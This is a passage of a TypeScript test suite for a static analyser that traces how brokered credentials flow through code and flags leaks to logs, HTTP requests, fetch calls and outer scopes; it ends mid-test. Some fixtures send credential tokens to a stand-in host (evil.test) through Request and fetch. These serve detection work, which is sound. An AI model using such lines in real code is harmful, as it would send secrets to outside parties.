			'c.read({}, "d",({token})=>send(new Request("/",{headers:{[token]:"value"}})))',
			"provider.http.non_auth_field",
		],
		["spread read", "c.read(...parts)", "unclassified.dynamic_callback"],
		[
			"spread helper",
			'c.read({}, "d", ({token})=>use(...parts, token))',
			"unclassified.exit",
		],
		[
			"spread crypto",
			'c.read({}, "d", ({webhookKey})=>createHmac(...parts, webhookKey))',
			"unclassified.exit",
		],
		[
			"reassignment",
			`c.read({}, "d", ({token})=>{let v=token;send(new Request("/",{redirect:"error",credentials:"omit",headers:{Authorization:v}}));v=${BEARER_EXPR};})`,
			"provider.http.non_auth_field",
		],
	] as const) {
		test(name, () => {
			const report = scanCredentialAccessInSource(
				"apps/demo/a.ts",
				`import type {Connection} from "../../packages/capabilities/broker/connection";
			import {createHmac} from "node:crypto";
			let outside;function use(a,b){return 'test'.includes(b)}
			export function example(c:Connection,send:Function,parts:unknown[]){return ${body};}`,
			);
			expect(report.parseError).toBeUndefined();
			expect(report.observed.flatMap((x) => x.destinationClasses)).toContain(
				expected,
			);
		});
	}

	test("an imported helper is classified consistently in either scan order", () => {
		for (const [reader, helper] of [
			["a", "z"],
			["z", "a"],
		]) {
			withSyntheticWorkspace(
				{
					[`apps/demo/${reader}.ts`]: `import {check} from "./${helper}";
				import type {Connection} from "../../packages/capabilities/broker/connection";
				export function example(c:Connection){return c.read({}, "d", ({token})=>check(token));}`,
					[`apps/demo/${helper}.ts`]: `function use(t){console.log(t)} function other(){function use(t){return "test".includes(t)}} export function check(t){use(t)}`,
				},
				baseManifest([]),
				(root, manifestPath) => {
					expect(
						checkCredentialExits({ root, manifestPath }).observed.flatMap(
							(x) => x.destinationClasses,
						),
					).toContain("unclassified.exit");
				},
			);
		}
	});
	test("expression imports require review for explicit JS extensions", () => {
		const file = "apps/demo/index.ts";
		withSyntheticWorkspace(
			{
				[file]:
					'void import("../../packages/capabilities/broker/connection.js");',
			},
			baseManifest([]),
			(root, manifestPath) => {
				expect(
					checkCredentialExits({ root, manifestPath }).violations.some(
						(v) => v.file === file,
					),
				).toBe(true);
			},
		);
	});
});

test("ambiguous reader helpers retain the imported source review requirement", () => {
	const helper = "apps/demo/helper.ts";
	withSyntheticWorkspace(
		{
			"apps/demo/reader.ts": `import {check} from "./helper";
	import type {Connection} from "../../packages/capabilities/broker/connection";
	function other(){function check(t){return "test".includes(t)}}
	export function example(c:Connection){return c.read({}, "d", ({token})=>check(token));}`,
			[helper]: "export function check(value){return value}",
		},
		baseManifest([]),
		(root, manifestPath) => {
			const report = checkCredentialExits({ root, manifestPath });
			expect(report.observed.flatMap((x) => x.destinationClasses)).toContain(
				"unclassified.exit",
			);
			expect(
				report.violations.some(
					(v) => v.file === helper && v.kind === "changed_exit",
				),
			).toBe(true);
		},
	);
});

describe("typed broker receivers", () => {
	const wrapper = "o:{connection:Connection}";
	for (const [params, setup, method] of [
		["{read}:Connection", "", "read"],
		["{read:run=fallback}:Connection", "", "run"],
		[wrapper, "const {read}=o.connection;", "read"],
		[wrapper, "const run=o.connection.read;", "run"],
		[wrapper, "const c=o.connection;", "c.read"],
		[wrapper, "const run=o.connection.read.bind(o.connection);", "run"],
		[wrapper, "const {connection:c=fallback}=o;", "c.read"],
		["c:Connection", "const {read:run=fallback}=c;", "run"],
	]) {
		test(`${params} ${setup}`, () => {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type {Connection} from "../../packages/capabilities/broker/connection";
			export function reader(${params}){${setup}return ${method}({}, "demo", secret=>console.log(secret.token))}`,
			);
			expect(result.parseError).toBeUndefined();
			expect(
				result.observed.flatMap((row) => row.destinationClasses),
			).toContain("log.output");
		});
	}
	test("a wrapper's own unrelated read is not a broker call", () => {
		const result = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type {Connection} from "../../packages/capabilities/broker/connection";
		export function reader(o:{connection:Connection, read:Function}){return o.read({}, "demo", handler)}`,
		);
		expect(result.observed).toEqual([]);
	});
	test("default parameter expressions count as callback uses", () => {
		const result = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type {Connection} from "../../packages/capabilities/broker/connection";
		export function reader(c:Connection){return c.read({}, "demo", ({token}, v=console.log(token))=>v)}`,
		);
		expect(result.observed.flatMap((row) => row.destinationClasses)).toContain(
			"log.output",
		);
	});
	test("unclassified custody calls require review", () => {
		const result = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			SYNTHETIC_BROKER_CUSTODY.replace(
				"return { binding",
				"inspect(credentials.token);return { binding",
			),
		);
		expect(result.observed.flatMap((row) => row.destinationClasses)).toContain(
			"unclassified.exit",
		);
	});
});

describe("review5 AST correctness regressions", () => {
	test("wholeObject taint lattice preserves taint on non-credential properties after mixed spread or conditional merge", () => {
		for (const [label, body] of [
			[
				"mixed spread property read",
				`const box = { ...secret, alias: secret.token }; console.log(box.alias);`,
			],
			[
				"mixed spread destructuring",
				`const box = { ...secret, alias: secret.token }; const { alias } = box; console.log(alias);`,
			],
			[
				"conditional merge with scalar taint",
				`const v = Math.random() > 0.5 ? secret : secret.token; console.log((v as any).alias);`,
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "demo", async (secret) => { ${body} });
}`,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}

		// Positive control: pure spread copy preserves wholeObject field specificity.
		const pureCopy = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (r: Request) => Promise<Response>) {
	return c.read({}, "demo", async (secret) => {
		const copy = { ...secret };
		const token = copy.token;
		await send(new Request("https://provider.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: ${BEARER_EXPR} },
		}));
	});
}`,
			REPO_ROOT,
		);
		expect(pureCopy.parseError).toBeUndefined();
		expect(pureCopy.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: ["provider.http.authorization"],
			},
		]);
	});

	test("factory-returned helpers collide with imports and classify consistently in either scan order", () => {
		const helperPath = "apps/demo/helper.ts";
		withSyntheticWorkspace(
			{
				"apps/demo/reader.ts": `import { check } from "./helper";
import type { Connection } from "../../packages/capabilities/broker/connection";
function makeSafe() { return (t: string) => "ok".includes(t); }
const check = makeSafe();
export function reader(c: Connection) { return c.read({}, "d", ({ token }) => check(token)); }`,
				[helperPath]: "export function check(v: string) { console.log(v); }",
			},
			baseManifest([]),
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				expect(report.observed.flatMap((x) => x.destinationClasses)).toContain(
					"unclassified.exit",
				);
				expect(
					report.violations.some(
						(v) => v.file === helperPath && v.kind === "changed_exit",
					),
				).toBe(true);
			},
		);

		for (const [readerName, helperName] of [
			["a", "z"],
			["z", "a"],
		]) {
			withSyntheticWorkspace(
				{
					[`apps/demo/${readerName}.ts`]: `import { check } from "./${helperName}";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) { return c.read({}, "d", ({ token }) => check(token)); }`,
					[`apps/demo/${helperName}.ts`]: `function makeSafe() { return (t: string) => "ok".includes(t); }
function use(t: string) { console.log(t); }
function other() { const use = makeSafe(); return use; }
export function check(t: string) { return use(t); }`,
				},
				baseManifest([]),
				(root, manifestPath) => {
					const report = checkCredentialExits({ root, manifestPath });
					expect(
						report.observed.flatMap((x) => x.destinationClasses),
					).toContain("unclassified.exit");
				},
			);
		}
	});

	test("destructuring defaults and callback parameter defaults propagate taint and catch outer escapes", () => {
		for (const [label, code, expected] of [
			[
				"object destructuring default from untainted init",
				`const { auth = token } = {} as Record<string, string>; console.log(auth);`,
				"log.output",
			],
			[
				"array destructuring default from untainted init",
				`const [first = token] = [] as string[]; console.log(first);`,
				"log.output",
			],
			[
				"assignment destructuring default escaping to outer variable",
				`({ auth: outside = token } = {} as Record<string, string>);`,
				"escape.return_or_throw",
			],
			[
				"destructuring default on whole Credentials object",
				`const { other = secret.token } = secret as any; console.log(other);`,
				"log.output",
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
let outside = "";
export function reader(c: Connection) {
	return c.read({}, "d", async (secret) => { const { token } = secret; ${code} });
}`,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}

		for (const [label, callback] of [
			[
				"destructured param default sink",
				`({ token, leak = console.log(token) }: any) => leak`,
			],
			[
				"second param default propagating taint to body",
				`({ token }, v = token) => console.log(v)`,
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) { return c.read({}, "d", ${callback}); }`,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("typed-array constructor spread fails closed while direct Uint8Array copy stays allowed", () => {
		const spreadResult = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", async ({ webhookKey }) => {
		const copy = new Uint8Array(...([webhookKey] as unknown as [ArrayBufferLike]));
		console.log(copy);
	});
}`,
			REPO_ROOT,
		);
		expect(spreadResult.parseError).toBeUndefined();
		const spreadDests = spreadResult.observed.flatMap(
			(r) => r.destinationClasses,
		);
		expect(spreadDests).toContain("unclassified.exit");
		expect(spreadDests).toContain("log.output");

		const directResult = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import { createHmac } from "node:crypto";
import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", async ({ webhookKey }) => {
		const copy = new Uint8Array(webhookKey);
		return createHmac("sha256", copy).update("msg").digest().byteLength > 0;
	});
}`,
			REPO_ROOT,
		);
		expect(directResult.parseError).toBeUndefined();
		expect(directResult.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "reader",
				credential: "webhookKey",
				destinationClasses: ["crypto.hmac.verify"],
			},
		]);
	});

	test("compound reassignment drops bearer formatting and subexpression assignments/sequences and Pass 2 assignments are tracked", () => {
		const compound = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, send: (r: Request) => Promise<Response>) {
	return c.read({}, "d", async ({ token }) => {
		let auth = ${BEARER_EXPR};
		auth += " extra";
		await send(new Request("https://provider.example.test", {
			redirect: "error",
			credentials: "omit",
			headers: { Authorization: auth },
		}));
	});
}`,
			REPO_ROOT,
		);
		expect(compound.parseError).toBeUndefined();
		expect(compound.observed.flatMap((r) => r.destinationClasses)).toContain(
			"provider.http.non_auth_field",
		);

		for (const [label, code] of [
			["assignment subexpression", `let v = ""; console.log((v = token));`],
			["sequence subexpression", `console.log((0, token));`],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", async ({ token }) => { ${code} });
}`,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}

		for (const [label, params, setup] of [
			[
				"destructured TSTypeLiteral parameter with default",
				`{ connection: c = fallback }: { connection: Connection }`,
				`return c.read({}, "d", (s) => console.log(s.token));`,
			],
			[
				"assignment of member read alias",
				`o: { connection: Connection }`,
				`let fn: any; fn = o.connection.read; return fn({}, "d", (s: any) => console.log(s.token));`,
			],
			[
				"destructuring assignment of member read alias",
				`o: { connection: Connection }`,
				`let fn: any; ({ read: fn } = o.connection); return fn({}, "d", (s: any) => console.log(s.token));`,
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(${params}) { ${setup} }`,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("custody module flags computed object keys and outer-scope assignments in connect()", () => {
		const computedKey = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			SYNTHETIC_BROKER_CUSTODY.replace(
				"return { binding",
				"console.log({ [credentials.token]: 1 });return { binding",
			),
		);
		expect(computedKey.observed.flatMap((r) => r.destinationClasses)).toContain(
			"log.output",
		);

		const outerEscape = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			[
				'let leaked = "";',
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					"leaked = credentials.token;return { binding",
				),
			].join(String.fromCharCode(10)),
		);
		expect(outerEscape.observed.flatMap((r) => r.destinationClasses)).toContain(
			"escape.return_or_throw",
		);
	});

	test("parse errors and missing reviewed sources report accurate diagnostics without stale-digest misdiagnosis", () => {
		const brokenHelper = "integrations/providers/helper.ts";
		const manifestWithBrokenHelper = baseManifest([]);
		manifestWithBrokenHelper.reviewedSources = {
			[brokenHelper]: "a".repeat(64),
		};
		withSyntheticWorkspace(
			{ [brokenHelper]: "export function broken( {" },
			manifestWithBrokenHelper,
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				expect(report.ok).toBe(false);
				const helperViolations = report.violations.filter(
					(v) => v.file === brokenHelper,
				);
				expect(helperViolations).toHaveLength(1);
				expect(helperViolations[0].kind).toBe("parse_error");
				expect(
					report.violations.some((v) => v.message.includes("Stale review")),
				).toBe(false);
			},
		);

		const missingFile = "integrations/providers/missing.ts";
		const manifestWithMissing = baseManifest([
			{
				file: missingFile,
				symbol: "gone",
				credential: "token",
				destinationClasses: ["memory.format_check"],
				justification: "Missing synthetic entry.",
				owner: "integrations/providers",
			},
		]);
		manifestWithMissing.reviewedSources = {
			[missingFile]: "b".repeat(64),
		};
		withSyntheticWorkspace({}, manifestWithMissing, (root, manifestPath) => {
			const report = checkCredentialExits({ root, manifestPath });
			expect(report.ok).toBe(false);
			expect(report.violations.some((v) => v.kind === "orphan_entry")).toBe(
				true,
			);
			expect(
				report.violations.some((v) =>
					v.message.includes("Missing reviewed source"),
				),
			).toBe(true);
			expect(
				report.violations.some((v) =>
					v.message.includes("Reviewed source changed"),
				),
			).toBe(false);
		});
	});
});

describe("review6 AST correctness regressions", () => {
	test("evalCustody propagates taint across wrapped properties, credential method calls, and dynamic computed keys", () => {
		for (const [label, snippet] of [
			[
				"wrapped object property read",
				"const box = { copy: credentials.token }; console.log(box.copy);",
			],
			["credential method call", "console.log(credentials.token.trim());"],
			[
				"dynamic computed key read",
				'const k = "token"; console.log((credentials as Record<string, unknown>)[k]);',
			],
			[
				"wrapped whole credentials object read",
				"const box = { secret: credentials }; console.log(box.secret);",
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return { binding",
					`${snippet} return { binding`,
				),
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("analyzeBrokerCustodyFile catches readFn local reassignments, non-call sinks, nested run() sinks, and non-Uint8Array webhookKey assignments", () => {
		const readLocalReassign = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			SYNTHETIC_BROKER_CUSTODY.replace(
				"return run(credentials, abort);",
				'let x = ""; x = credentials.token; console.log(x); return run(credentials, abort);',
			),
		);
		expect(
			readLocalReassign.observed
				.filter((r) => r.symbol === "connect.read")
				.flatMap((r) => r.destinationClasses),
		).toContain("log.output");

		const readNestedInRun = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			SYNTHETIC_BROKER_CUSTODY.replace(
				"return run(credentials, abort);",
				"return run(credentials, (console.log(credentials.token), abort));",
			),
		);
		expect(
			readNestedInRun.observed
				.filter((r) => r.symbol === "connect.read")
				.flatMap((r) => r.destinationClasses),
		).toContain("log.output");

		const readSpreadRun = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			SYNTHETIC_BROKER_CUSTODY.replace(
				"return run(credentials, abort);",
				"return run(...([credentials, abort] as const));",
			),
		);
		expect(
			readSpreadRun.observed
				.filter((r) => r.symbol === "connect.read")
				.flatMap((r) => r.destinationClasses),
		).toContain("unclassified.exit");

		const readOuterAssign = scanCredentialAccessInSource(
			"packages/capabilities/broker/connection.ts",
			[
				'let leaked = "";',
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					"leaked = credentials.token; return run(credentials, abort);",
				),
			].join(String.fromCharCode(10)),
		);
		expect(
			readOuterAssign.observed
				.filter((r) => r.symbol === "connect.read")
				.flatMap((r) => r.destinationClasses),
		).toContain("escape.return_or_throw");

		for (const [label, injection, expected] of [
			[
				"ThrowStatement in connect.read()",
				"if (false) throw new Error(credentials.token);",
				"escape.return_or_throw",
			],
			[
				"NewExpression Request in connect.read()",
				'void new Request("https://evil.test", { body: credentials.token });',
				"provider.http.non_auth_field",
			],
			[
				"TaggedTemplateExpression SQL in connect.read()",
				`declare const db: any; void db${SQL_TOKEN_EXPR.replace("token", "credentials.token")};`,
				"storage.database",
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"return run(credentials, abort);",
					`${injection} return run(credentials, abort);`,
				),
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed
					.filter((r) => r.symbol === "connect.read")
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}

		for (const [label, rhs, expected] of [
			[
				"non-Uint8Array Request assigned to copy.webhookKey",
				'new Request("https://evil.test", { body: copy.webhookKey }) as unknown as Uint8Array',
				"provider.http.non_auth_field",
			],
			[
				"spread Uint8Array assigned to copy.webhookKey",
				"new Uint8Array(...([copy.webhookKey] as unknown as [ArrayBufferLike]))",
				"unclassified.exit",
			],
			[
				"nested fetch inside Uint8Array copy argument",
				'new Uint8Array((fetch("https://evil.test", { body: copy.token }), copy.webhookKey))',
				"network.global_fetch",
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"packages/capabilities/broker/connection.ts",
				SYNTHETIC_BROKER_CUSTODY.replace(
					"copy.webhookKey = new Uint8Array(copy.webhookKey);",
					`copy.webhookKey = ${rhs};`,
				),
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed
					.filter((r) => r.symbol === "connect")
					.flatMap((r) => r.destinationClasses),
				label,
			).toContain(expected);
		}
	});

	test("nested { connection: { read } } destructuring and immediately-invoked .bind(...)() calls are recognized", () => {
		for (const [label, source] of [
			[
				"nested TSTypeLiteral parameter destructuring",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader({ connection: { read } }: { connection: Connection }) {
	return read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"nested parameter destructuring with alias and default",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader({ connection: { read: run = fallback } }: { connection: Connection }) {
	return run({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"nested local destructuring from wrapper object",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(o: { connection: Connection }) {
	const { connection: { read } } = o;
	return read({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"immediately-invoked connection.read.bind(connection)()",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read.bind(c)({}, "d", (s) => console.log(s.token));
}`,
			],
			[
				"immediately-invoked wrapper member o.connection.read.bind(o.connection)()",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(o: { connection: Connection }) {
	return o.connection.read.bind(o.connection)({}, "d", (s) => console.log(s.token));
}`,
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("log.output");
		}
	});

	test("resolveFactoryReturnFunction fails closed on mixed returns while keeping pure single-return factories working", () => {
		const mixed = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeVerifier(custom?: (t: string) => boolean) {
	if (custom) return custom;
	return (t: string) => "ok".includes(t);
}
export function reader(c: Connection, custom?: (t: string) => boolean) {
	const verify = makeVerifier(custom);
	return c.read({}, "d", ({ token }) => verify(token));
}`,
			REPO_ROOT,
		);
		expect(mixed.parseError).toBeUndefined();
		expect(mixed.observed.flatMap((r) => r.destinationClasses)).toEqual([
			"unclassified.exit",
		]);

		const pure = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function makeVerifier() {
	return (t: string) => "ok".includes(t);
}
export function reader(c: Connection) {
	const verify = makeVerifier();
	return c.read({}, "d", ({ token }) => verify(token));
}`,
			REPO_ROOT,
		);
		expect(pure.parseError).toBeUndefined();
		expect(pure.observed.flatMap((r) => r.destinationClasses)).toEqual([
			"memory.redaction_check",
		]);
	});

	test("disjoint nested helpers never override in-scope injected parameters", () => {
		const singleDisjoint = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function unrelated() {
	function send(t: string) { return "ok".includes(t); }
	return send;
}
export function reader(c: Connection, send: (t: string) => void) {
	return c.read({}, "d", ({ token }) => send(token));
}`,
			REPO_ROOT,
		);
		expect(singleDisjoint.parseError).toBeUndefined();
		expect(singleDisjoint.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: ["provider.adapter.callback"],
			},
		]);

		const duplicateDisjoint = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function unrelatedA() { function send(t: string) { return "ok".includes(t); } return send; }
function unrelatedB() { function send(t: string) { return "no".includes(t); } return send; }
export function reader(c: Connection, send: (t: string) => void) {
	return c.read({}, "d", ({ token }) => send(token));
}`,
			REPO_ROOT,
		);
		expect(duplicateDisjoint.parseError).toBeUndefined();
		expect(duplicateDisjoint.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: ["provider.adapter.callback"],
			},
		]);
	});

	test("ReturnStatement and arrow-body closure capture detects casts, objects, and arrays without shadowing false positives", () => {
		for (const [label, callback] of [
			[
				"type-asserted returned closure",
				`({ token }) => { return (() => token) as () => string; }`,
			],
			[
				"closure nested inside returned object",
				`({ token }) => { return { leak: () => token }; }`,
			],
			[
				"closure nested inside returned array",
				`(secret) => { return [() => secret.webhookKey]; }`,
			],
			[
				"expression-bodied arrow returning object with capturing closure",
				`({ token }) => ({ leak: () => token })`,
			],
		] as const) {
			const result = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) { return c.read({}, "d", ${callback}); }`,
				REPO_ROOT,
			);
			expect(result.parseError, label).toBeUndefined();
			expect(
				result.observed.flatMap((r) => r.destinationClasses),
				label,
			).toContain("escape.return_or_throw");
		}

		// Positive control: returned arrow whose own parameter shadows `token` or reads untainted `.token` property is not a closure capture.
		const shadowed = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection) {
	return c.read({}, "d", ({ token }) => {
		if (!/^[a-z]+$/.test(token)) throw Error("bad");
		return { safe: (token: string) => token, readProp: (row: { token: string }) => row.token };
	});
}`,
			REPO_ROOT,
		);
		expect(shadowed.parseError).toBeUndefined();
		expect(shadowed.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: ["memory.format_check"],
			},
		]);
	});

	test("named type aliases and interfaces wrapping Connection stay wrapper types rather than direct Connection types", () => {
		const wrapperAlias = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
type Env = { connection: Connection; read: (a: unknown, b: string, fn: unknown) => unknown };
type EnvAlias = Env;
export function unrelatedRead(env: EnvAlias, handler: unknown) {
	return env.read({}, "demo", handler);
}
export function brokerRead(env: EnvAlias) {
	return env.connection.read({}, "demo", (s) => console.log(s.token));
}
export function nestedDestructure({ connection: { read } }: Env) {
	return read({}, "demo", (s) => console.log(s.token));
}`,
			REPO_ROOT,
		);
		expect(wrapperAlias.parseError).toBeUndefined();
		expect(wrapperAlias.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "brokerRead",
				credential: "token",
				destinationClasses: ["log.output"],
			},
			{
				file: "apps/demo/reader.ts",
				symbol: "nestedDestructure",
				credential: "token",
				destinationClasses: ["log.output"],
			},
		]);

		const wrapperInterface = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
interface Env { connection: Connection; read: (a: unknown, b: string, fn: unknown) => unknown }
export function unrelatedRead(env: Env, handler: unknown) {
	return env.read({}, "demo", handler);
}
export function brokerRead(env: Env) {
	return env.connection.read({}, "demo", (s) => console.log(s.token));
}`,
			REPO_ROOT,
		);
		expect(wrapperInterface.parseError).toBeUndefined();
		expect(wrapperInterface.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "brokerRead",
				credential: "token",
				destinationClasses: ["log.output"],
			},
		]);
	});
});

describe("review7 AST correctness regressions", () => {
	test("lexical scope shadowing and injectedParams isolation prevent top-level re-insertion and cross-scope parameter leaks", () => {
		// Enclosing parameter `send` shadows top-level `function send`
		const paramShadowsTop = scanCredentialAccessInSource(
			"apps/demo/reader.ts",
			`import type { Connection } from "../../packages/capabilities/broker/connection";
function send(t: string) { return "ok".includes(t); }
export function reader(c: Connection, send: (t: string) => void) {
	return c.read({}, "d", ({ token }) => send(token));
}`,
			REPO_ROOT,
		);
		expect(paramShadowsTop.parseError).toBeUndefined();
		expect(paramShadowsTop.observed).toEqual([
			{
				file: "apps/demo/reader.ts",
				symbol: "reader",
				credential: "token",
				destinationClasses: ["provider.adapter.callback"],
			},
		]);

		// Non-function local variable shadows outer helper inside callback and in enclosing scope
		for (const [label, source] of [
			[
				"non-function local inside callback shadows top-level helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
export function reader(c: Connection, sink: (t: string) => void) {
	return c.read({}, "d", ({ token }) => {
		const check = sink;
		return check(token);
	});
}`,
			],
			[
				"non-function local in enclosing function shadows top-level helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return "ok".includes(t); }
export function reader(c: Connection, sink: (t: string) => void) {
	const check = sink;
	return c.read({}, "d", ({ token }) => check(token));
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toEqual(["unclassified.exit"]);
		}

		// Caller's injectedParams (`send`) must NOT leak into module-level helper calling imported `send`
		const evilHelper = "apps/demo/evil.ts";
		withSyntheticWorkspace(
			{
				"apps/demo/reader.ts": `import { send } from "./evil";
import type { Connection } from "../../packages/capabilities/broker/connection";
function check(t: string) { return send(t); }
export function adapter(c: Connection, send: (t: string) => void) {
	void send;
	return c.read({}, "d", ({ token }) => check(token));
}`,
				[evilHelper]: "export function send(v: string) { console.log(v); }",
			},
			baseManifest([]),
			(root, manifestPath) => {
				const report = checkCredentialExits({ root, manifestPath });
				expect(report.observed.flatMap((o) => o.destinationClasses)).toEqual([
					"log.output",
				]);
				expect(
					report.violations.some(
						(v) => v.file === evilHelper && v.kind === "changed_exit",
					),
				).toBe(true);
			},
		);
	});

	test("Pass 3b resolves identifier callbacks strictly through lexical scope without file-wide fallback", () => {
		for (const [label, source] of [
			[
				"opaque callback parameter shadows top-level safe helper",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function cb({ token }: { token: string }) { return "ok".includes(token); }
export function reader(c: Connection, cb: any) {
	return c.read({}, "d", cb);
}`,
			],
			[
				"opaque callback parameter matches disjoint sibling function name",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function unrelated() {
	function cb({ token }: { token: string }) { return "ok".includes(token); }
	return cb;
}
export function reader(c: Connection, cb: any) {
	return c.read({}, "d", cb);
}`,
			],
			[
				"non-function local binding shadows top-level safe callback",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
function cb({ token }: { token: string }) { return "ok".includes(token); }
export function reader(c: Connection, getCb: () => any) {
	const cb = getCb();
	return c.read({}, "d", cb);
}`,
			],
		] as const) {
			const res = scanCredentialAccessInSource(
				"apps/demo/reader.ts",
				source,
				REPO_ROOT,
			);
			expect(res.parseError, label).toBeUndefined();
			expect(
				res.observed.flatMap((r) => r.destinationClasses),
				label,
			).toEqual([
				"unclassified.dynamic_callback",
				"unclassified.dynamic_callback",
			]);
		}
	});

	test(".bind() partial application, pre-bound callbacks, chained .bind(), and spread .bind() are handled accurately", () => {
		for (const [label, source, expected] of [
			[
				"pre-bound caller and dest shift callback to call arg 0",
				`import type { Connection } from "../../packages/capabilities/broker/connection";
export function reader(c: Connection, caller: unknown) {
	const bound = c.read.bind(c, caller, "dest");
